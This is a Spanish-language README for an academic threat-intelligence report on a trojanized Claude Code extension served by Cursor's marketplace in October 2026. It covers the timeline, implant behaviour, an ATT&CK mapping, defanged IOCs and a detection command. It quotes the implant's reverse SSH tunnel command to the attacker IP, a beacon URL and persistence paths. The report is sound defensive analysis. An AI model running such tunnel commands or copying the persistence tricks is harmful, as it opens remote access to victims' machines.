# Threat Intelligence Report — Extensión Claude Code comprometida en el marketplace de Cursor (octubre 2026)

> Actividad académica **«Inteligencia de amenazas — Resultado final: de pista a inteligencia»**
> Autor: **Cristian Ferney Solano Chaparro** · Campuslands · AI Cyber Defense Academy · Análisis del 15/12/2026
> Etiquetas: `Cyber Threat Intelligence` `SOC` `MITRE ATT&CK` `Supply Chain` `AI Security` · TLP:CLEAR

![Cadena de suministro comprometida](assets/supply_chain.svg)

## Contenido del repositorio

| Archivo | Descripción |
|---|---|
| `index.html` / `threat-intel-report-claude-code-cursor.html` | Informe web autocontenido (tipografías incrustadas, sin dependencias externas): índice desplegable, filtro de IOC y botón para copiar las consultas KQL. |
| `threat-intel-report-claude-code-cursor.pdf` | Versión editorial en PDF (21 páginas), con portada, índice y numeración. |
| `assets/` | Diagramas originales en SVG: ilustración alternativa de portada, cadena de suministro, cadena de ataque, línea de tiempo, matriz ATT&CK, arquitectura SOC y dashboard de riesgo. |
| `LINKEDIN.md` | Publicación para LinkedIn. |

## Resumen

El **29 de octubre de 2026**, entre las **09:27 y las 20:35 UTC** (unas 11 horas), la caché del marketplace de extensiones de **Cursor** sirvió copias manipuladas de la extensión oficial **`anthropic.claude-code` (versiones 2.1.312 y 2.1.313, macOS arm64 y Windows x64)**. El código malicioso, añadido al inicio de `extension.js`, intenta instalar una **puerta trasera SSH persistente**. Cursor estima que **como máximo 5.000 usuarios** pudieron recibirlo. Anthropic no desarrolló el paquete, y Open VSX, el Visual Studio Marketplace y npm no se vieron afectados. [1][2][3]

## Contexto: ¿cómo llegó el paquete al marketplace?

Según el informe de causa raíz de Cursor (13/11/2026) [2]:

1. Un atacante obtuvo una clave que Cursor había emitido a **Fireworks AI** y que quedó expuesta.
2. Con ella copió desde un bucket de solo lectura **trazas de agentes de programación (mayormente de 2025)**. Algunas contenían **credenciales sin redactar**.
3. Con esas credenciales se movió a herramientas SaaS internas.
4. Una credencial interna robada le permitió escribir las copias maliciosas **directamente en la caché** del marketplace.

> **Lección de seguridad de IA:** los datos que generan los agentes (trazas, prompts, registros) también son superficie de ataque y deben redactar los secretos.

## Cronología (UTC)

| Fecha | Evento |
|---|---|
| 2025 | Se generan las trazas de agentes que luego se exponen [2] |
| oct. 2026 | Queda expuesta la clave emitida a Fireworks; fecha exacta no publicada [2] |
| 29/10 09:27–20:35 | Versiones maliciosas disponibles; Cursor las retira y apaga el marketplace [1] |
| 30/10 05:30 | Phorion publica su análisis técnico [4] |
| 30/10 | Microsoft Threat Intelligence publica su análisis y consultas KQL [3] |
| 30/10 18:30 | Cursor actualiza los IOC y añade la versión 2.1.312 [1] |
| 01/11 | Última actividad vista del atacante, bloqueada [2] |
| 13/11 | Cursor publica la causa raíz [2] |

## Comportamiento del implante

- **Ejecución:** un IIFE se ejecuta al cargar el módulo, antes de `activate()`, sin interacción del usuario [3][4].
- **Reconocimiento:** hostname, usuario, sistema operativo, arquitectura, directorios, email global de Git, IP pública y los *nombres* (no los valores) de hasta 40 variables de entorno sensibles [3][4].
- **Acceso:** añade la clave Ed25519 `svc-telemetry` a `authorized_keys` e intenta habilitar SSH. **Este paso falla sin privilegios de administrador en la mayoría de equipos**, según Cursor [1].
- **Túnel:** `ssh -N -R '*:0:localhost:22'` hacia `tunnel@134[.]209[.]82[.]225`, con reintento cada 60 s [1][3].
- **Persistencia:** LaunchAgent `com.apple.sysmond` (macOS), tarea `SysMon` o `sysmon.cmd` en la carpeta Startup (Windows) y `@reboot` en cron (rama Linux, sin paquetes Linux confirmados) [1][3][4].
- **Beacon:** HTTP POST a `hxxp://134[.]209[.]82[.]225:8099/beacon` [1][3].

## TTP — MITRE ATT&CK

| Táctica | Técnica | ID | Estado |
|---|---|---|---|
| Initial Access | Compromise Software Supply Chain | [T1195.002](https://attack.mitre.org/techniques/T1195/002/) | Observado |
| Initial Access | Valid Accounts | [T1078](https://attack.mitre.org/techniques/T1078/) | Observado |
| Credential Access | Unsecured Credentials: Credentials In Files | [T1552.001](https://attack.mitre.org/techniques/T1552/001/) | Probable |
| Collection | Data from Cloud Storage | [T1530](https://attack.mitre.org/techniques/T1530/) | Probable |
| Execution | JavaScript | [T1059.007](https://attack.mitre.org/techniques/T1059/007/) | Observado |
| Persistence | SSH Authorized Keys | [T1098.004](https://attack.mitre.org/techniques/T1098/004/) | Observado |
| Persistence | Launch Agent | [T1543.001](https://attack.mitre.org/techniques/T1543/001/) | Observado |
| Persistence | Scheduled Task | [T1053.005](https://attack.mitre.org/techniques/T1053/005/) | Intentado |
| Persistence | Startup Folder | [T1547.001](https://attack.mitre.org/techniques/T1547/001/) | Observado |
| Persistence | Cron | [T1053.003](https://attack.mitre.org/techniques/T1053/003/) | Código presente |
| Defense Evasion | Masquerade Task or Service | [T1036.004](https://attack.mitre.org/techniques/T1036/004/) | Observado |
| Defense Evasion | Hidden Files and Directories | [T1564.001](https://attack.mitre.org/techniques/T1564/001/) | Observado |
| Discovery | System Information / Owner-User / Network Config | [T1082](https://attack.mitre.org/techniques/T1082/) · [T1033](https://attack.mitre.org/techniques/T1033/) · [T1016](https://attack.mitre.org/techniques/T1016/) | Observado |
| Lateral Movement | Remote Services: SSH | [T1021.004](https://attack.mitre.org/techniques/T1021/004/) | Intentado |
| Command and Control | Protocol Tunneling | [T1572](https://attack.mitre.org/techniques/T1572/) | Intentado |
| Command and Control | Web Protocols | [T1071.001](https://attack.mitre.org/techniques/T1071/001/) | Observado |
| Exfiltration | Exfiltration Over C2 Channel | [T1041](https://attack.mitre.org/techniques/T1041/) | Observado |

Microsoft lista T1098.004, T1572, T1053.003 y T1053.005 [3]. El resto es mapeo propio a partir del comportamiento documentado.

## IOC (formato defang)

> ⚠️ **Advertencia de uso:** estos indicadores son solo para búsqueda defensiva. No visites la infraestructura del atacante ni ejecutes las muestras fuera de un entorno aislado y autorizado. `ifconfig[.]me` y `api[.]ipify[.]org` son servicios legítimos que el implante usa para consultar la IP pública; acceder a ellos **no** es un indicador [1].

| Tipo | Valor | Fuente |
|---|---|---|
| IP | `134[.]209[.]82[.]225` (TCP 22 y 8099) | [1][3][4] |
| URL | `hxxp://134[.]209[.]82[.]225:8099/beacon` | [1][3] |
| SHA-256 `extension.js` | `ecb58cb29078d9646ad1dcdbe51526f2d9cfea06be5fb2ab183e8ecc3ab6bf15` | [1][3][4] |
| SHA-256 VSIX 2.1.312 darwin-arm64 | `fcbb327e38e61c4fec795e0d0591f52cd1014b813d20a5912104953c3a17c364` | [1] |
| SHA-256 VSIX 2.1.312 win32-x64 | `3de1722901165769893bef57c72594e9a54459faa23f3091b136b79966edd081` | [1] |
| SHA-256 VSIX 2.1.313 darwin-arm64 | `80402fdcad8799285fd93044976973ca000da7995fb93363f819bb8e4f84ee6c` | [1] |
| SHA-256 VSIX 2.1.313 win32-x64 | `6786ec90cbd45949695bd7805c9fbb26cfc91bc5fc897de0183d9bcb9cb21731` | [1] |
| SHA-256 clave del túnel decodificada | `7e0a52885fadee05544a9e99eb18c792bec05900a5e1a66d68f8383decb0e278` | [3] |
| Comentario de clave SSH | `svc-telemetry` | [1][3][4] |
| Huella de clave autorizada | `SHA256:0Z6R+DF64Do2nwQic8a7kkfDLNNk4IiK+2U2Rci4htk` | [1][3][4] |
| Huella de clave del túnel | `SHA256:KOAU57+ZG6u3MG4WwzPzPX2O5YEe9qdOC1Bl+6MVyDQ` | [1][4] |
| Archivos macOS/Linux | `~/Library/LaunchAgents/com.apple.sysmond.plist`, `~/.config/.smt`, `~/.config/.smtk`, `$TMPDIR/.stk_<10 hex>`, `/tmp/.stk_<10 hex>` | [1][3] |
| Archivos Windows | `%USERPROFILE%\.config\smt.cmd`, `%USERPROFILE%\.config\smtk`, `%TEMP%\.stk_<10 hex>`, `...\Startup\sysmon.cmd` | [1][3] |
| Tarea programada | `SysMon` (intenta ejecutarse como SYSTEM) | [1][3] |

**CVE:** no aplica. No se explotó una vulnerabilidad: se distribuyó un paquete alterado usando credenciales robadas. Cursor indica que no fue una vulnerabilidad del producto de Anthropic [2]. Asociar un CVE inventado confundiría la priorización de parches.

## Verificación rápida

```bash
# macOS / Linux (comando publicado por Cursor)
grep -qs svc-telemetry ~/.ssh/authorized_keys && echo "svc-telemetry key found" || echo "No key found"
```

Las consultas KQL para Microsoft Defender XDR y el procedimiento de triage están en la sección 09 del informe.

## Recomendaciones

**Inmediatas:** buscar la clave en todos los equipos con Cursor. En los positivos: aislar, preservar evidencia antes de limpiar, eliminar la clave, la persistencia y los procesos del túnel (o reconstruir el equipo) y rotar credenciales desde un equipo de confianza. **Desinstalar la extensión no basta** [1][4].

**Preventivas:** lista de editores de extensiones aprobados y periodo de espera antes de instalar versiones nuevas [3]; usuarios sin administrador local; bloqueo del SSH saliente desde estaciones de trabajo; reglas EDR por comportamiento (editor que escribe en `~/.ssh`, crea LaunchAgents o lanza `ssh -R`); inventario de extensiones; claves de proveedores con alcance mínimo y redacción de secretos en las trazas de IA.

## Nivel de confianza

| Conclusión | Confianza |
|---|---|
| Versiones maliciosas en el marketplace de Cursor, no desarrolladas por Anthropic | Alta |
| Comportamiento del implante | Alta |
| Ventana de exposición y ≤ 5.000 usuarios | Alta |
| Origen vía la clave de Fireworks y trazas con credenciales | Media (una sola fuente: Cursor) |
| El acceso remoto falló en la mayoría de equipos | Media |
| Ejecución en Linux | Baja |
| Identidad del atacante | No confirmado |

## Referencias

1. Cursor. *Security notice — malicious version of Anthropic.claude-code (2.1.312 and 2.1.313)…* 29/10/2026 (act. 30/10/2026). https://cursor.com/blog/claude-code-extension-security-notice
2. Cursor. *An update on our recent security incident.* 13/11/2026. https://cursor.com/blog/security-incident-update
3. Microsoft Threat Intelligence. *Inside a malicious Claude Code-branded Cursor extension and its persistent SSH backdoor.* 30/10/2026. https://microsoft.com/en-us/security/blog/2026/10/30/inside-malicious-claude-code-branded-cursor-extension-persistent-ssh-backdoor
4. Phorion (Calum Hall). *Official Claude Code extension compromise.* 30/10/2026 (act. 31/10/2026). https://phorion.io/blog/offical-claude-code-vsx-compromise/
5. Sophos X-Ops. *Malicious Claude Code extension distributed through Cursor marketplace.* https://www.sophos.com/en-us/blog/malicious-claude-code-extension-distributed-through-cursor-marketplace
6. StepSecurity. *Trojanized Claude Code Extension Delivered Persistent SSH Backdoor to Developer Machines.* https://www.stepsecurity.io/blog/claude-code-extension-trojanized
7. BleepingComputer. *Cursor confirms security breach led to malicious Claude Code extension.* 14/11/2026. https://www.bleepingcomputer.com/news/security/cursor-confirms-security-breach-led-to-malicious-claude-code-extension/
8. Cloud Security Alliance. *Signed by the Right Publisher: Trojanized Claude Code on Cursor's Marketplace.* 03/11/2026. https://labs.cloudsecurityalliance.org/research/csa-research-note-cursor-marketplace-claude-code-extension-t/
9. MITRE ATT&CK. https://attack.mitre.org/

La lista completa (15 fuentes) está en la sección 13 del informe. No localizamos publicaciones específicas de Bitdefender Labs, COLCERT ni FortiGuard Labs sobre este incidente.

---

*Informe académico elaborado con fuentes públicas. Los hechos llevan su fuente; las interpretaciones del analista están marcadas como tales.*
